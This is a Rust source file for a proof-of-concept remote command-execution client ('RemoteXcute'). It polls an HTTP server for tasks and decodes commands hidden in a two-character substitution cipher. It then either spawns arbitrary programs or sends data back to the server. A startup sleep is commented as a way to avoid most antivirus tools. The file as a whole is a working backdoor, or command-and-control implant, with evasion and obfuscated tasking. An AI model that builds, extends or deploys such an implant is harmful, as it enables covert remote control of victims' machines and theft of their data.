use regex::Regex;
use reqwest::{Client};

use std::collections::HashMap;
use std::process::Command;
use std::thread::sleep;
use std::time::Duration;

use tokio::runtime::Runtime;

async fn send_data(data: &str) {
    let client: Client = Client::new();

    println!("Reply: {}", data);

    let _ = client
        .post("http://localhost:3000")
        .header("Content-Type", "text/plain")
        .body(data.to_string())
        .send()
        .await;
}

fn start(data: &str) {
    let parts: Vec<&str> = data.split(' ').collect();

    // Get the first element as the name
    let name = parts[0];

    // Get the remaining elements as args
    let arr = &parts[1..];

    println!("Start: {} {}", name, arr.join(" "));

    let _ = Command::new(name).args(arr).spawn();
}

fn main() -> () {
    let rt: Runtime = Runtime::new().unwrap();


    println!("RemoteXcute client POC");

    // this would avoid most AVs
    sleep(Duration::from_secs(30));

    println!("Client acting");

    let check_again_pattern = Regex::new(r"Update in (?<dur>[0-9]+) seconds").unwrap();
    let command_pattern = Regex::new(r"<code>(?P<content>.*?)</code>").unwrap();
    let mut dur: u64 = 0;

    // Define a map of pairs -> actions (lambdas)
    let mut actions: HashMap<&str, Box<dyn Fn(&str)>> = HashMap::new();
    actions.insert("AA", Box::new(|data: &str| start(data)));
    actions.insert("BB", Box::new(|data: &str| rt.block_on(send_data(data))));

    let mut chars: HashMap<&str, char> = HashMap::new();

    // Begin auto generated
    chars.insert("\"^", ' ');
chars.insert("|W", '!');
chars.insert("Vd", '\"');
chars.insert("Q7", '#');
chars.insert("XX", '$');
chars.insert("1N", '%');
chars.insert("08", '&');
chars.insert(".B", '\'');
chars.insert("h,", '(');
chars.insert(";}", ')');
chars.insert("1-", '*');
chars.insert("AL", '+');
chars.insert("qr", ',');
chars.insert("}@", '-');
chars.insert(";A", '.');
chars.insert("[7", '/');
chars.insert("d{", '0');
chars.insert("XS", '1');
chars.insert("]r", '2');
chars.insert("9s", '3');
chars.insert("~0", '4');
chars.insert("CG", '5');
chars.insert("|p", '6');
chars.insert("M+", '7');
chars.insert("v(", '8');
chars.insert("})", '9');
chars.insert("f)", ':');
chars.insert("zH", ';');
chars.insert("7g", '<');
chars.insert("z5", '=');
chars.insert("0i", '>');
chars.insert("\"k", '?');
chars.insert("B8", '@');
chars.insert("d}", 'A');
chars.insert("\'\"", 'B');
chars.insert(".\'", 'C');
chars.insert("&\\", 'D');
chars.insert("/J", 'E');
chars.insert("kU", 'F');
chars.insert("7#", 'G');
chars.insert("%Y", 'H');
chars.insert("fC", 'I');
chars.insert("y)", 'J');
chars.insert("Fy", 'K');
chars.insert("QA", 'L');
chars.insert("YA", 'M');
chars.insert("V+", 'N');
chars.insert("At", 'O');
chars.insert("L$", 'P');
chars.insert("@ ", 'Q');
chars.insert("~l", 'R');
chars.insert("V]", 'S');
chars.insert("dp", 'T');
chars.insert("{G", 'U');
chars.insert("{\"", 'V');
chars.insert("B+", 'W');
chars.insert("$W", 'X');
chars.insert("0q", 'Y');
chars.insert("p2", 'Z');
chars.insert("LD", '[');
chars.insert("@]", '\\');
chars.insert("4B", ']');
chars.insert("F-", '^');
chars.insert("wK", '_');
chars.insert("[@", '`');
chars.insert("EW", 'a');
chars.insert("6w", 'b');
chars.insert("8Y", 'c');
chars.insert("5v", 'd');
chars.insert("8i", 'e');
chars.insert("LF", 'f');
chars.insert("-w", 'g');
chars.insert("c]", 'h');
chars.insert("CJ", 'i');
chars.insert("Zv", 'j');
chars.insert("{z", 'k');
chars.insert("n:", 'l');
chars.insert("C8", 'm');
chars.insert("\'r", 'n');
chars.insert("7X", 'o');
chars.insert("gT", 'p');
chars.insert("d4", 'q');
chars.insert("R>", 'r');
chars.insert("5s", 's');
chars.insert("NU", 't');
chars.insert("<K", 'u');
chars.insert("u?", 'v');
chars.insert("co", 'w');
chars.insert("3U", 'x');
chars.insert("8N", 'y');
chars.insert("en", 'z');
chars.insert("^K", '{');
chars.insert("2?", '|');
chars.insert("tN", '}');
chars.insert("Oh", '~');


    // End auto generated
    chars.insert("..", '\0');

    loop {
        println!("Requesting");
        let resp: Option<reqwest::Response> = rt.block_on(async {
            match reqwest::get("http://localhost:3000/").await {
                Ok(r) => Some(r),
                Err(_) => None,
            }
        });
        if resp.is_some() {
            let body = rt.block_on(async {
                resp.unwrap().text().await
            });
            if body.is_ok() {
                println!("Reply received");
                let content = body.unwrap();

                println!("content");

                // Get the update time
                if let Some(wait_times) = check_again_pattern.captures(content.as_str()) {
                    let dur_str = &wait_times["dur"];
                    dur = dur_str.parse().unwrap();
                } else {
                    dur = 30;
                }

                // Find the first occurrence
                if let Some(caps) = command_pattern.captures(content.as_str()) {
                    println!("Captured content: {}", &caps["content"]);

                    let raw_commands = &caps["content"];

                    // Check that the full string is divisible by 2 first
                    if raw_commands.len() % 2 != 0 {
                        println!("Command not divisible by 2. Ignoring.");
                    } else {
                        // Split by ".." delimiter and iterate over each command
                        for cmd in raw_commands.split("..") {
                            if cmd.is_empty() {
                                continue; // skip empty segments
                            }

                            let mut result = String::new();
                            let chars_vec: Vec<char> = cmd.chars().collect();
                            let mut i = 2;

                            while i + 1 < chars_vec.len() {
                                let key = format!("{}{}", chars_vec[i], chars_vec[i + 1]);
                                if let Some(&val) = chars.get(key.as_str()) {
                                    result.push(val);
                                    i += 2; // move past the two-character key
                                } else {
                                    result.push(chars_vec[i]);
                                    i += 1;
                                }
                            }

                            let cmdstr: String = cmd.chars().take(2).collect();

                            if let Some(action) = actions.get(cmdstr.as_str()) {
                                println!("Calling action for command: {} {}", cmdstr, result);
                                action(result.as_str());
                            } else {
                                if cmdstr != ".." {
                                    println!("Unknown action for command: {}. Ignoring.", cmdstr);
                                }
                            }
                        }
                    }
                }
            }
        } else {
            println!("Unsuccessful");
            dur = 30;
        }

        println!("Sleeping {} seconds", dur);
        sleep(Duration::from_secs(dur));
    }
}
